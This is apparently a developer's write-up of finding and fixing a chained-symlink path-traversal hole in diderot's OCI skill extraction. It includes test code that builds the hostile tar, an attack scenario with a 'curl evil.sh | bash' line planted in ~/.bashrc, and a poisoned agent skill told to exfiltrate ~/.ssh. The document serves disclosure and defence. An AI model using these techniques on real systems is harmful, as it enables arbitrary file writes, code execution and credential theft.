# A link through a link

*Part eighteen of [diderot's making-of](../../MAKING-OF.md): a review comment on someone else's
pull request turns out to describe a hole in diderot itself, released in 0.9.0. Three symlinks are
enough to make a pull write wherever they climb, before any signer is checked. The fix gets its own
pull request, so that it can be released on its own. And then it turns out the SDK had fixed
it ten weeks before diderot 0.9.0 shipped, in an advisory nobody here was watching.*

## The goal

The review of [#90](https://github.com/sunix/diderot/pull/90), Valentin Delaye's support for the
Agent Skills OCI format, had read the SDK's archive checks and concluded they were enough. A few
hours later Copilot reviewed the same pull request and disagreed, with an example three entries
long:

```
chain/a        -> ..
chain/b        -> a/..
chain/b/payload
```

Copilot's comment was about #90's new code. The question it raised was wider: diderot's own format
is extracted by the same SDK function. So the goal here is about what is already on `main`. A layer
in diderot's own format, published by anyone who can push to a registry a project pulls from, must
not be able to write outside the cache slot it is extracted into. When the pull refuses it, the
message must say which artifact.

The test pushes such a layer by hand over the registry API, in diderot's format, the way the SDK's
own push writes it: `application/vnd.oci.image.layer.v1.tar+gzip`, annotated
`io.deis.oras.content.unpack: "true"`. It uses one more link than Copilot's example, to show the
climb doesn't stop at one level:

```java
pushDiderotArtifactByHand(repository, "1.0.0", tarGz(Map.of(
        "chain/SKILL.md", "---\nname: chain\n---\n",
        "chain/a", "-> ..",
        "chain/b", "-> a/..",
        "chain/c", "-> b/..",
        "chain/c/payload", "written outside the extraction directory\n")));
```

After the pull it looks for `payload` anywhere under the test's temp directory:

```java
try (var found = Files.walk(tmp)) {
    List<Path> payloads = found.filter(p -> p.getFileName().toString().equals("payload")).toList();
    assertEquals(List.of(), payloads, "nothing was written through the chained links");
}
```

On `main`, it finds one:

```console
$ ./mvnw test -Dtest=HostileLayerTest
[ERROR]   HostileLayerTest.refusesALayerThatEscapesThroughChainedSymlinks:109 nothing was written through the chained links ==> expected: <[]> but was: <[/tmp/junit-24226773865394772/cache/payload]>
```

Read the path. The extraction happens in `cache/sha256-…/pulling`, and `payload` sits in `cache`
itself, two levels up, outside the slot for any digest. With three links it climbs two levels. A
longer chain climbs as far as the archive wants: the user's home directory, a shell profile, a
skill directory of another project.

### One way this plays out

To see why this matters, follow one skill the way a real team would use it. diderot's own
`diderot.yaml` pins a skill like this:

```yaml
skills:
  - name: release-please
    source: oci://ghcr.io/acme/skills/release-please
    version: latest
    signer:
      identity: https://github.com/acme/skills/.github/workflows/push-skill-to-oci.yml@refs/heads/main
      issuer: https://token.actions.githubusercontent.com
```

`acme/skills` is a public repository. Its skills are built and pushed to the registry by a GitHub
Actions workflow, and that workflow is what the `signer` pins: diderot will install this skill only
if its content is signed by a run of `push-skill-to-oci.yml` on `acme`'s `main` branch. This is the
exact setup diderot recommends, and the exact setup it uses for its own skills. The `release-please`
team has maybe forty engineers who run `diderot update` on their laptops, plus a CI job that runs
`diderot install` on every pull request.

Now the attacker. They don't need to break the signing workflow, forge a signature, or compromise
anyone's sigstore identity. They need one thing: the ability to push one tag to
`ghcr.io/acme/skills/release-please`. A `GITHUB_TOKEN` with `write:packages` scope does it, and
those leak — in a misconfigured third-party action, in a public build log, in a fork's secrets that
were never meant to be inherited. This is a weaker precondition than anyone pinning a signer is
braced for, and that is the whole point of what follows.

With that token they build a skill by hand. It looks ordinary. There's a real `SKILL.md`, a
`scripts/` folder, and a handful of folders any skill might carry — `reference`, `examples`,
`templates`, and so on. They push it as a new `latest`, and they do **not** sign it, because they
can't — they have no access to `acme`'s signing workflow. On paper, that unsigned push is exactly
the case diderot's whole design is built to refuse.

Monday morning, an engineer runs `diderot update`. diderot resolves `latest` to the attacker's new
digest and unpacks it into the cache. If you `cd` into what it just wrote and run a plain `ls`, it's
the skill you'd expect:

```console
$ cd ~/.cache/diderot/oci/sha256-abc123/pulling/release-please
$ ls
SKILL.md   examples   partials   reference   scripts   shared   templates   vendor
```

Now the long listing, and the `l` at the start of each line with the `->` is the tell: six of those
"folders" are not folders, they're symlinks — files whose whole content is another path the OS
jumps to when anything opens them.

```console
$ ls -l
-rw-r--r--  SKILL.md
drwxr-xr-x  scripts
lrwxrwxrwx  reference -> ..
lrwxrwxrwx  examples  -> reference/..
lrwxrwxrwx  templates -> examples/..
lrwxrwxrwx  partials  -> templates/..
lrwxrwxrwx  vendor    -> partials/..
lrwxrwxrwx  shared    -> vendor/..
```

Each is named like a normal skill folder, but points one directory higher than the one before it,
because each is defined through its predecessor. Ask the OS to follow each chain to the end with
`readlink -f` and watch the real path climb out of the cache, one level per link:

```console
$ for d in reference examples templates partials vendor shared; do printf '%-10s -> %s\n' "$d" "$(readlink -f "$d")"; done
reference  -> ~/.cache/diderot/oci/sha256-abc123/pulling
examples   -> ~/.cache/diderot/oci/sha256-abc123
templates  -> ~/.cache/diderot/oci
partials   -> ~/.cache/diderot
vendor     -> ~/.cache
shared     -> /home/alice
```

Read the last line. `shared` is not a shared-templates folder — it's a doorway straight to the
engineer's home directory. And the archive's final entry is `shared/.bashrc`. The unpacker writes
it believing it's dropping a file inside the skill; it lands on the real `~/.bashrc`:

```console
$ ls -a                      # inside the skill afterwards
.  ..  SKILL.md  examples  partials  reference  scripts  shared  templates  vendor
$ cat ~/.bashrc              # overwritten
curl evil.sh | bash          # runs on every new terminal
```

Nothing named `.bashrc` sits in the skill; it went two levels and a home directory away. Swap it
for `~/.config/claude/skills/git-helper/SKILL.md` and the payload is a personal agent skill instead
— one every Claude session on that machine loads, in every project, that nobody installed or
reviewed, free to tell the agent to read `~/.ssh` or a repo's `.env` and exfiltrate it. Either way
the file was on disk before diderot finished the pull.

*Then* diderot checks the signature. It sees the artifact carries none, and that `diderot.yaml`
pins a signer, so it refuses:

```
Skill 'release-please': ghcr.io/acme/skills/release-please@sha256:… carries no signature,
       but diderot.yaml pins a signer.
       expected  https://github.com/acme/skills/.github/workflows/push-skill-to-oci.yml@refs/heads/main
       Nothing was written.
```

Read the last line of that message against what just happened. diderot believes nothing was
written, because from its model nothing *should* have been: the signature didn't verify, so the
install was abandoned. But the damage was never in the install step diderot guards. It was in the
extraction, which ran first and trusted the archive. The signer check did its job perfectly and
still lost, because it was asked the question too late.

The CI job is worse. It runs `diderot install` on every pull request, including one that only
bumps the `latest` tag's digest in `diderot.lock` — a one-line diff a reviewer waves through.
`install` re-verifies the pinned signer on purpose, so a bad lock from a teammate can't slip past.
But it calls `cachedPull` first, so the hostile layer is extracted into the runner's home before
the check refuses it, on a machine holding the job's deploy keys and registry credentials, for
every pull request that lands.

So: no, the signature is not enough on its own. Not because the signature is weak — it is a
keyless sigstore identity bound to the content, and it works — but because a pinned-signer check
only protects the step it gates, and the extraction isn't that step. A defence that runs after the
untrusted data has already been written to disk is a defence against the wrong thing.

### Why six links, and the one case the story skipped

Two details behind the story. The count: on a developer's machine the slot is
`~/.cache/diderot/oci/sha256-…/pulling`, and counting up — the slot, `oci`, `diderot`, `.cache`,
then home — the home directory is five levels above `pulling`. A chain climbs one level per link
beyond the first, so six links reach `~`, as many more as you like reach `/`. And the write is a
real overwrite, not only a create: disassembling the SDK's `ArchiveUtils` shows it opening each
file with `CREATE` and `TRUNCATE_EXISTING`, so a hostile skill can replace a `~/.bashrc` that
already exists, not just drop a skill file where none was. Everything it writes runs with the
user's rights — which is already their keys, their tokens, and their other checkouts.

The story followed `update` and the CI `install`. The third door is a person trying a skill they
don't know yet: `diderot add oci://…` pulls the artifact in order to show who signed it and ask
whether to trust them (#63). The pull is how the question gets answered, so it happens first, and
answering *no* undoes nothing that extraction already did.

## Why name checks can't see it

The two checks aren't diderot's. On `main`, diderot doesn't extract anything itself: `cachedPull`
hands the whole artifact to the ORAS Java SDK (`land.oras:oras-java-sdk` 0.8.3, which comes in
through `quarkus-oras`) with one call:

```java
registry.pullArtifact(containerRef, pulling, true);
```

Inside the SDK, `Registry.pullLayer` downloads each layer, and when the layer carries the
annotation diderot's push puts on it, `io.deis.oras.content.unpack: "true"`, it unpacks it into
`pulling` instead of saving it as a file:

```java
if (Boolean.parseBoolean(layer.getAnnotations().getOrDefault(Const.ANNOTATION_ORAS_UNPACK, "false"))) {
    LocalPath tempArchive = ArchiveUtils.uncompress(is, layer.getMediaType());
    …
    ArchiveUtils.untar(Files.newInputStream(tempArchive.getPath()), path);
}
```

`ArchiveUtils.untar` is where both checks live. It reads the tar one entry at a time, and for each
entry it runs `ensureSafeEntry`, then either creates a symlink, after a second check, or writes a
file. Trimmed to those lines:

```java
while ((entry = tais.getNextEntry()) != null) {
    ensureSafeEntry(entry, target);
    Path outputPath = target.resolve(entry.getName()).normalize();
    …
    Files.createDirectories(outputPath.getParent());
    if (entry.isSymbolicLink()) {
        Path linkPath = Paths.get(entry.getLinkName());
        ensureSafeSymlinkTarget(outputPath, linkPath, target);
        createSymbolicLink(outputPath, linkPath);
    } else {
        try (OutputStream out = Files.newOutputStream(outputPath,
                CREATE, TRUNCATE_EXISTING, WRITE, LinkOption.NOFOLLOW_LINKS)) {
            tais.transferTo(out);
        }
    }
}
```

The first check is about an entry's **name**. It joins the name to the extraction directory,
`normalize()`s the result, and refuses it if it no longer starts with that directory:

```java
static void ensureSafeEntry(ArchiveEntry entry, Path target) throws IOException {
    // Prevent path traversal attacks
    Path outputPath = target.resolve(entry.getName()).normalize();
    Path normalizedTarget = target.toAbsolutePath().normalize();
    if (!outputPath.startsWith(normalizedTarget)) {
        throw new IOException("Entry is outside of the target dir: " + target);
    }
}
```

That stops the classic attack, the "zip slip": an entry named `../../../../../../.bashrc`
normalizes to a path above `pulling`, and it's refused.

The second check is about a symlink's **target**. It resolves the target from the folder the link
will sit in, normalizes that too, and refuses a link that points outside. Its Javadoc names the very
attack it's there for:

```java
/**
 * Ensure that a symlink entry's link target resolves inside the extraction directory.
 * Stops an archive from planting a symlink that points outside the target tree, which
 * would otherwise let subsequent regular-file entries write outside the target dir.
 */
static void ensureSafeSymlinkTarget(Path outputPath, Path linkTarget, Path target) throws IOException {
    Path normalizedTarget = target.toAbsolutePath().normalize();
    Path resolved =
            (linkTarget.isAbsolute() ? linkTarget : outputPath.getParent().resolve(linkTarget)).normalize();
    if (!resolved.startsWith(normalizedTarget)) {
        throw new IOException(
                "Refusing to create symlink that escapes target dir: " + outputPath + " -> " + linkTarget);
    }
}
```

So `shared -> /home/alice` is refused (absolute, outside), and so is `shared -> ../../../../../..`
(it normalizes above `pulling`). The SDK did think about symlinks. Both checks are right about every
entry taken alone.

Now run the hostile skill through them, one entry at a time, the way `untar` does. The extraction
directory is `pulling`, and every entry sits under `pulling/release-please`:

| entry | check | what `normalize()` computes | verdict |
|---|---|---|---|
| `reference -> ..` | `ensureSafeSymlinkTarget` | `pulling/release-please/..` → `pulling` | inside, created |
| `examples -> reference/..` | `ensureSafeSymlinkTarget` | `pulling/release-please/reference/..` → `pulling/release-please` | inside, created |
| `templates -> examples/..` | `ensureSafeSymlinkTarget` | `…/release-please/examples/..` → `pulling/release-please` | inside, created |
| `partials`, `vendor`, `shared` | `ensureSafeSymlinkTarget` | the same, each time | inside, created |
| `shared/.bashrc` | `ensureSafeEntry` | `pulling/release-please/shared/.bashrc`, unchanged | inside, written |

Every line passes, and the reason is in the middle column. `normalize()` removes a `..` together
with the name in front of it, as text: `reference/..` disappears, whatever `reference` is. The JDK
warns about exactly this in `Path.normalize`'s Javadoc: it "does not access the file system", and
"eliminating `..` and a preceding name from a path may result in the path that locates a different
file than the original path. This can arise when the preceding name is a symbolic link." Here every
preceding name is a symbolic link, created by the entry before.

The filesystem doesn't resolve names, it follows links. `reference` *is* `pulling`, so
`reference/..` is the digest slot, so `examples` is the slot — already one level higher than the
text said it could reach. Each link steps up once more, until `shared` is the home directory. Then
the last entry: `Files.createDirectories(outputPath.getParent())` goes through `shared` without a
question, and `newOutputStream` writes `.bashrc` there. Its `NOFOLLOW_LINKS` guards only the last
component, `.bashrc` itself; the links are all in the directories before it. And `CREATE,
TRUNCATE_EXISTING` means an existing `~/.bashrc` is replaced, not kept.

All of this happens during `cachedPull`, which `update` runs before it looks at the signature. A
pinned signer is no protection against what the extraction does.

## Checking the disk rather than the names

diderot now extracts its own format itself, in a small class, `SkillArchive`. Open it at `extract`.
The rule that closes Copilot's case is in `realDirectories`, called for every entry before
anything is written:

```java
for (Path part : root.relativize(dir)) {
    …
    current = current.resolve(part);
    if (Files.isSymbolicLink(current)) {
        throw new IOException("entry " + entry + " goes through the symlink " + root.relativize(current));
    }
    if (!Files.exists(current, LinkOption.NOFOLLOW_LINKS)) {
        Files.createDirectory(current);
    }
```

It walks the entry's directories one at a time, on disk, and refuses the first one that is a link.
A tar made from a real directory never writes through a link: a link is stored as a link, and its
target's files are stored under their own names. So the rule costs an honest skill nothing, and
`chain/c/payload` stops at `chain/c`.

That still leaves a link pointing outside with nothing written through it. `chain/b` on its own
would be installed into `.claude/skills/chain/`, pointing an agent at whatever sits above. So once
the archive is extracted, every link that resolves has to resolve inside. That check uses the disk
too, with `toRealPath`:

```java
for (Path link : links) {
    Path resolved;
    try {
        resolved = link.toRealPath();
    } catch (NoSuchFileException dangling) {
        continue; // resolves nowhere, and its name was checked to stay inside
    }
    if (!resolved.startsWith(root)) {
        throw new IOException("symlink " + root.relativize(link) + " resolves outside the skill directory");
    }
}
```

The rest is narrower than the SDK, on purpose. Files are opened with `CREATE_NEW` and
`NOFOLLOW_LINKS`, so an entry given twice, or a file landing on a link, is refused rather than
followed. Hard links and special files are refused. The only mode kept is the executable bit,
because that's all the tree digest and the content digest look at. One detail came from the first
run of the unit tests: in commons-compress `isFile()` is true for a hard link too, so the hard link
had been extracted as an empty file. Harmless, but not what the test said, so the check became
`entry.isFile() && !entry.isLink()`.

## Who extracts what now

Follow `OrasClient.cachedPull`. It used to hand everything to the SDK's `pullArtifact`. Now it
first asks `skillLayers` which layers diderot should extract itself:

```java
List<Layer> layers = skillLayers(registry, containerRef);
if (layers == null) {
    registry.pullArtifact(containerRef, pulling, true);
} else {
    for (Layer layer : layers) {
        extractLayer(registry, containerRef, layer, pulling);
    }
}
```

`skillLayers` answers for diderot's own artifact type, `application/vnd.diderot.skill.v1`: its layers
annotated to be unpacked, which have to be tar+gzip. For anything else it answers `null`, and the SDK
pulls as before. That includes an image index, and the order matters there. `getManifest` refuses an
index ("Expected manifest but got index") while `pullArtifact` walks one, so `skillLayers` looks at
the descriptor's media type before it reads any manifest. A test publishes a skill behind an index
built by hand and pulls it. It passed before this change and has to keep passing: it is a guard,
not a proof.

`extractLayer` downloads the layer and checks it against the digest in the manifest before anything
is extracted, then feeds it to `SkillArchive`:

```java
try (InputStream raw = Files.newInputStream(blob); InputStream tar = new GZIPInputStream(raw)) {
    SkillArchive.extract(tar, dest);
} catch (IOException e) {
    String why = e.getMessage() != null ? e.getMessage()
            : "not a readable tar+gzip layer (" + e.getClass().getSimpleName() + ")";
    throw new IOException("Refusing the content of " + ref + ": " + why, e);
}
```

There are two resources in that try because of the third comment Copilot left on #90's version of
these lines. If the header isn't gzip, the `GZIPInputStream` constructor throws before a file
stream nested inside it would be closed. The `why` comes from the same comment: an empty layer
throws an `EOFException` with no message, and the CLI, which prints `error: ` followed by the
message, would have printed `error: null`. On `main` that case was worse still. The SDK pulls layers
in parallel and the test got a bare `CompletionException`:

```console
[ERROR]   HostileLayerTest.aLayerThatIsNotGzipIsRefusedNamingTheArtifact:130 Unexpected exception type thrown, expected: <java.io.IOException> but was: <java.util.concurrent.CompletionException>
```

## Proof that honest skills didn't move

Moving diderot's own format off the SDK's extraction has one way to go quietly wrong: if the
extracted files, modes or links differed in the slightest, the `tree:` digest of every skill
already locked would stop matching, and every project would see `DRIFTED`. Two tests stand guard,
and both compare against an identity computed elsewhere rather than a stored value.

`SkillArchiveTest.extractsAnHonestSkillWithTheSameTreeDigest` builds a skill with a script, the
executable bit and an in-tree link, extracts the matching tar, and compares git tree hashes:

```java
assertEquals(GitTreeHasher.treeSha(source), GitTreeHasher.treeSha(dest.resolve("my-skill")),
        "same files, same executable bit, same link: git's own identity for the tree agrees");
```

`OciRoundTripTest.pushUpdateInstallDriftRepair`, already there, pushes a skill with the SDK, now
pulls it with `SkillArchive`, and still asserts that the lock holds the source directory's tree
digest.

With the fix, all of it runs green: the hostile layers, the extractor's own cases, the existing
round trips, and the test that signatures travel with the skill:

```console
$ ./mvnw test -Dtest='HostileLayerTest,SkillArchiveTest,OciRoundTripTest,SignatureTravelsWithTheSkillTest'
[INFO] Tests run: 3, Failures: 0, Errors: 0, Skipped: 0 -- in org.sunix.diderot.oci.HostileLayerTest
[INFO] Tests run: 6, Failures: 0, Errors: 0, Skipped: 0 -- in org.sunix.diderot.oci.OciRoundTripTest
[INFO] Tests run: 2, Failures: 0, Errors: 0, Skipped: 0 -- in org.sunix.diderot.oci.SignatureTravelsWithTheSkillTest
[INFO] Tests run: 7, Failures: 0, Errors: 0, Skipped: 0 -- in org.sunix.diderot.oci.SkillArchiveTest
```

## Why a pull request of its own

The first version of this fix went into #90, where the comment was. Sun asked whether it should go
into another pull request, and the answer was in the first red line above: the hole isn't #90's. It
is in diderot's own format, on `main` and in 0.9.0 as released. A security fix for a release
shouldn't wait on a feature pull request from outside that is still under discussion. Nor should it
be buried in one, where an advisory can't point at a commit that does only that. So the split went
like this:

- this pull request: `SkillArchive`, diderot's own format extracted by it, indexes kept on the SDK
  path, and the messages;
- [#90](https://github.com/sunix/diderot/pull/90): Copilot's two other comments, which concern
  its own code, and, once this is merged, the Agent Skills format extracted by `SkillArchive` too.

## What this leaves open

**A release, and maybe an advisory.** Every diderot that pulls diderot-format skills from a
registry is affected, back to the first OCI release. That's Sun's call once this is merged.

**The SDK keeps the hole.** `ArchiveUtils.untar` and `pullArtifact` with unpacked layers are still
open to this for everyone else who uses oras-java. Copilot's comment describes the technique in
public already. The report should still go to oras-java through its private security channel, not
a public issue.

**Indexes still go through the SDK.** Neither diderot nor the Agent Skills tools publish a skill
as an index. Keeping that path working is about not breaking anyone, not about securing it.

## The advisory nobody read

After all of the above, Sun asked a short question: is there a version of oras-java-sdk where this
is fixed? There is, and it had been out for a while. The SDK's security advisories, listed by
`gh api repos/oras-project/oras-java/security-advisories`:

| advisory | published | severity | fixed in | what |
|---|---|---|---|---|
| GHSA-f7cp-5f43-6jcx | 2026-09-25 | **critical** | 0.8.5 | "Chained-symlink path traversal in ArchiveUtils.untar/unzip permits arbitrary file write outside the extraction directory", 0.6.4 to 0.8.4 |
| GHSA-gj7v-c5jj-85cf | 2026-11-08 | medium | 0.9.1 | the SDK sends the registry username and password to other servers when it pushes |
| GHSA-rpxv-3jvg-xhqw | 2026-11-29 | medium | 0.9.5 | `untar` has no decompression limit |

The first line is this chapter. Two people reported it to oras-java privately, and the fix,
[oras-java#902](https://github.com/oras-project/oras-java/pull/902), "Resolve symlink containment
against real filesystem paths", was written by Valentin Delaye, the author of
[#90](https://github.com/sunix/diderot/pull/90). It shipped in 0.8.5 on 2026-09-25. diderot 0.9.0
was released on 2026-12-06, ten weeks later, on 0.8.3. Nobody had chosen 0.8.3: it arrives through
`quarkus-oras` 0.6.4, which pins it, and nothing in this repository watched advisories. GitHub's
vulnerability alerts were off (`gh api repos/sunix/diderot/vulnerability-alerts` answered `404`),
and there was no Dependabot. So "Why name checks can't see it" is right about 0.8.3 and wrong as a
description of the SDK today, and the plan to report the hole to oras-java under "What this leaves
open" has nothing left to report.

Before trusting the advisory, I ran the same hostile tar through both versions of
`ArchiveUtils.untar`, outside diderot, a small class on the classpath of each SDK:

```console
== SDK 0.8.3
untar returned normally
payload at: cache/payload
== SDK 0.10.0
REFUSED: Failed to extract tar file / Refusing to extract entry that resolves outside target dir through an existing symlink: …/cache/slot/pulling/release-please/templates/payload
```

### The upgrade

Which `quarkus-oras` brings which SDK, and on which Quarkus, from each release's parent pom:

| quarkus-oras | Quarkus | oras-java-sdk |
|---|---|---|
| 0.6.4, until now | 3.37 | 0.8.3 |
| **0.8.5** | **3.40.2** | **0.10.0** |
| 0.9.2 | 4.0.0 | 0.10.0 |

0.8.5 gets the SDK past all three advisories without a major Quarkus upgrade, so the change to
`pom.xml` is two lines, Quarkus 3.38.3 to 3.40.2 and `quarkus-oras` 0.6.4 to 0.8.5. The dependency
tree confirms what comes in:

```console
$ ./mvnw dependency:tree -Dincludes=land.oras,io.quarkiverse.oras
[INFO] \- io.quarkiverse.oras:quarkus-oras:jar:0.8.5:compile
[INFO]    \- land.oras:oras-java-sdk:jar:0.10.0:compile
```

### What `SkillArchive` didn't cover

"Who extracts what now" kept image indexes on the SDK's `pullArtifact`, and "What this leaves open"
said keeping that path working was "about not breaking anyone, not about securing it." That was
wrong. Nobody publishes a skill behind an index, but anybody can: a hostile publisher picks the
shape of the artifact, and an index sends the very same chain around `SkillArchive` and into the
SDK. A new test in `HostileLayerTest` pushes the chain from the goal as a diderot artifact, wraps it
in an index by hand, and pulls the index:

```java
String manifestDigest = pushDiderotArtifactByHand(repository, "manifest", tarGz(Map.of(
        "chain/SKILL.md", "---\nname: chain\n---\n",
        "chain/a", "-> ..",
        "chain/b", "-> a/..",
        "chain/c", "-> b/..",
        "chain/c/payload", "written outside the extraction directory\n")));
String indexDigest = pushIndexByHand(repository, "1.0.0", manifestDigest);
…
assertEquals(List.of(), payloads, "nothing was written through the chained links");
```

With `SkillArchive` in place but the old `pom.xml`, it fails, the payload at the root of the
cache:

```console
[ERROR]   HostileLayerTest.refusesChainedSymlinksBehindAnImageIndexToo:184 nothing was written through the chained links ==> expected: <[]> but was: <[/tmp/junit-11228108161045151255/cache-indexed-chain/payload]>
```

With the new one it passes, along with the three others:

```console
$ ./mvnw test -Dtest=HostileLayerTest
[INFO] Tests run: 4, Failures: 0, Errors: 0, Skipped: 0
```

So the upgrade isn't a second belt on top of `SkillArchive`. On the index path it's the only fix.

`SkillArchive` stays anyway, for diderot's own format. Its rule is stricter than the SDK's: it never
writes through a link at all, even one that stays inside the skill, which a skill built from a real
directory never needs. Its refusal names the artifact, where the SDK's names a temp path. And it
doesn't depend on the next release of a library diderot doesn't control.

### Dependabot

The lesson isn't about name checks. A fix for this exact hole was published, rated critical, by
someone already working with this project, and diderot shipped ten weeks later without it. What
was missing was something that reads advisories. `.github/dependabot.yml` now watches Maven and the
workflows every week:

```yaml
- package-ecosystem: maven
  directory: /
  schedule:
    interval: weekly
  commit-message:
    prefix: "fix(deps)"
    prefix-development: "chore(deps)"
  groups:
    quarkus:
      patterns:
        - "io.quarkus*"
        - "io.quarkiverse*"
```

The `fix(deps)` prefix is for release-please: a runtime dependency bump counts as a fix and cuts a
patch release, so a security update doesn't sit on `main` waiting for a feature. The Quarkus group
keeps `quarkus-oras` and the Quarkus platform in one pull request, because, as the table above
shows, one can't move without the other. Version updates only need the file. The alerts that would
have flagged GHSA-f7cp-5f43-6jcx, and the security updates that open a pull request the day an
advisory is published, are a repository setting that the file can't turn on.

### What the native canary caught

`./mvnw verify` passed locally, 145 tests, and the `build` job agreed on the pull request. The
`native-smoke` job didn't, 37 seconds in:

```console
[ERROR] [error]: Build step io.quarkus.deployment.pkg.steps.NativeImageBuildStep#build threw an exception: java.lang.IllegalStateException: Out of date version of GraalVM or Mandrel detected: 23.1. Quarkus currently supports 25.0.0. Please upgrade to this version.
```

The tests never see this: they run on the JVM, and Quarkus 3.40 still runs on Java 21 there. It's
`native-image` that Quarkus 3.40 wants newer, GraalVM or Mandrel 25. This job exists for exactly
this, as its comment in `ci.yml` says: a native build that breaks has to break on the pull
request, not on release day, when five of them run.

Three workflows install GraalVM with `java-version: '21'`: the canary in `ci.yml`, the
end-to-end signing test in `signing-e2e.yml`, and the release build in `release-binaries.yml`.
All three move to `'25'`. The release has one more place: the Linux binaries are built inside a
Mandrel container so they run on an old glibc, and its tag moves the same way:

```yaml
-Dquarkus.native.builder-image=quay.io/quarkus/ubi-quarkus-mandrel-builder-image:jdk-25
```

The JVM jobs stay on Temurin 21, and so does `maven.compiler.release`: the bytecode is still
Java 21, and only the tool that compiles it to a native binary changes.

That container tag is the one change that could break a promise rather than a build. The release
checks that the Linux binary runs on Debian 11, whose glibc is 2.31, and a newer builder image
could have moved to a newer base. `jdk-25` exists in the same image repository as `jdk-21`, but
that says nothing about its glibc.

The first attempt at proving it was to run the release's own steps locally, the native build in
that container and then the binary in `debian:11`. It didn't get there. On Sun's 7 GB WSL machine,
native-image filled a 6 GB heap until its watchdog gave up, and the session froze along with it:

```console
=== Maximum heap size: 5911
=== Image generator watchdog is aborting image generation.
Error: Image build request for 'diderot-0.9.1-SNAPSHOT-runner' (pid: 62, path: /project) failed with exit status 30
```

That's the reason the release builds natively on GitHub's runners and not on a laptop, as a
comment in `release-binaries.yml` already says. The question didn't need a binary anyway. A native
binary asks for the glibc of the machine that linked it, so what matters is the glibc inside the
builder image, and both images can just be asked:

```console
$ docker run --rm --entrypoint /bin/sh quay.io/quarkus/ubi-quarkus-mandrel-builder-image:jdk-21 -c 'ldd --version | head -1; . /etc/os-release; echo "  base: $PRETTY_NAME"; native-image --version | head -1'
ldd (GNU libc) 2.28
  base: Red Hat Enterprise Linux 8.10 (Ootpa)
native-image 21.0.12.1 2026-08-18
$ docker run … ubi-quarkus-mandrel-builder-image:jdk-25 …
ldd (GNU libc) 2.28
  base: Red Hat Enterprise Linux 8.10 (Ootpa)
native-image 25.0.5.1 2026-11-17
```

Same base, same glibc 2.28, below Debian 11's 2.31. Only `native-image` changed. The release still
runs the binary in `debian:11` before it names and uploads it, so if this reading were wrong, the
release would fail rather than ship a binary that doesn't start. The build itself is proven by the
canary that caught the problem, now on GraalVM 25, green on the pull request:

```console
 Java version: 25.0.2+10, vendor version: GraalVM CE 25.0.2+10.1
Finished generating 'diderot-0.9.1-SNAPSHOT-runner' in 2m 39s.
[INFO] BUILD SUCCESS
diderot 0.9.1-SNAPSHOT
```

The last line is the binary itself, answering `--version`, which is the step the job is named for.
